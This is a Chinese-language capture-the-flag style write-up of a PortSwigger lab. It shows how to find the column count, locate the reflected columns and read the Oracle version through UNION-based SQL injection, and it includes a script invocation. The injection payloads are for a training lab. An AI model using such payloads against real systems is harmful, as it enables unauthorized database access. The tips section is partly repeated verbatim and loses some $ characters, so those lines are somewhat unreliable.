PortSwigger SQL Injection Lab 3 - Oracle 数据库类型与版本查询
1. 靶场信息
平台：PortSwigger Web Security Academy
模块：SQL Injection
关卡：SQL injection attack, querying the database type and version on Oracle
难度：PRACTITIONER
目标：利用 SQL 注入查询 Oracle 数据库的类型和版本字符串，并让它显示在网页上。
2. 漏洞原理
商品分类筛选参数 category 存在 SQL 注入。后台查询推测为： 
SELECT ... FROM products WHERE category = '用户输入'
该关卡使用 Oracle 数据库，因此需要注意 Oracle 的语法特点：
1. Oracle 的 SELECT 语句必须带 FROM dual，dual 是 Oracle 的虚拟表。
2. 需要先判断原查询有几列，再找到哪一列会回显到页面。
3. Oracle 的数据库版本信息位于视图 v$version 的 banner 列中。
4. 末尾注释符 -- 后必须保留空格，否则可能被 URL 解析吃掉，导致 SQL 语法错误 500。 
3. 手工验证过程
第一步：判断列数
在 Burp Suite 的 Params 面板中，将 category 参数改为：Accessories' order by 2--
页面正常显示，说明至少有 2 列。
再改为：Accessories' order by 3--
页面返回 500 Internal Server Error，说明第 3 列不存在，原查询共 2 列。
 第二步：找回显位
 将 category 改为：Accessories' union select 'a','b' from dual--
 页面回显 a 和 b，说明两列都可以作为回显位，同时确认数据库为 Oracle。
 第三步：查询 Oracle 版本
 将 category 改为：Accessories' union select banner,null from v$version-- -
或者：
Accessories' union select null,banner from v$version-- -
页面显示 Oracle 版本字符串，右上角变为绿色 Solved。
<img width="2560" height="1600" alt="lab3_web_solved" src="https://github.com/user-attachments/assets/1a35f7c2-769f-4946-b2ce-012b6dd42e2e" />
<img width="2560" height="1600" alt="lab3_burp_version" src="https://github.com/user-attachments/assets/c6e61498-125f-46af-a9b2-34083d52f078" />
5. Python 自动化脚本验证
脚本位置：
Security-Scripts/SQLi/sqli-lab-03.py
运行命令：
python sqli-lab-03.py "https://<YOUR-LAB-ID>.web-security-academy.net" "Accessories' union select banner,null from v$version-- -"
终端输出：
[+]SQL注入成功！成功获取Oracle数据库版本。
<img width="2560" height="1600" alt="lab3_python_success" src="https://github.com/user-attachments/assets/17995883-1028-439a-a2bb-76fd2334fc3b" />
6. 关键知识点与踩坑总结
Oracle 注入必须使用 FROM dual。
Oracle 版本查询视图是 v$version，字段是 banner。
UNION SELECT 列数必须和原查询一致，原查询是 2 列，因此用 banner,null 或 null,banner 占位。
在 Burp Repeater 的 Raw 请求行手改容易破坏 HTTP 请求行格式导致 Protocol error，建议在 Params 面板修改参数，让 Burp 自动处理编码。
PowerShell 中 version 会被当成变量展开，直接传参会把 vversion 截断成 v，导致 500。需要用反引号转义 v`$version，或改用单引号/写死 payload。
脚本判断成功条件不能只用 Oracle Database 或 CORE，因为题目页面本身就有这些提示字符串，容易误判。应检查状态码 200、排除 Internal Server Error，并确认商品区出现完整版本 banner 或页面出现 is-solved。
Oracle 版本查询视图是 v$version，字段是 banner。
UNION SELECT 列数必须和原查询一致，原查询是 2 列，因此用 banner,null 或 null,banner 占位。
在 Burp Repeater 的 Raw 请求行手改容易破坏 HTTP 请求行格式导致 Protocol error，建议在 Params 面板修改参数，让 Burp 自动处理编码。
PowerShell 中 version 会被当成变量展开，直接传参会把 vversion 截断成 v，导致 500。需要用反引号转义 v`$version，或改用单引号/写死 payload。
脚本判断成功条件不能只用 Oracle Database 或 CORE，因为题目页面本身就有这些提示字符串，容易误判。应检查状态码 200、排除 Internal Server Error，并确认商品区出现完整版本 banner 或页面出现 is-solved。 
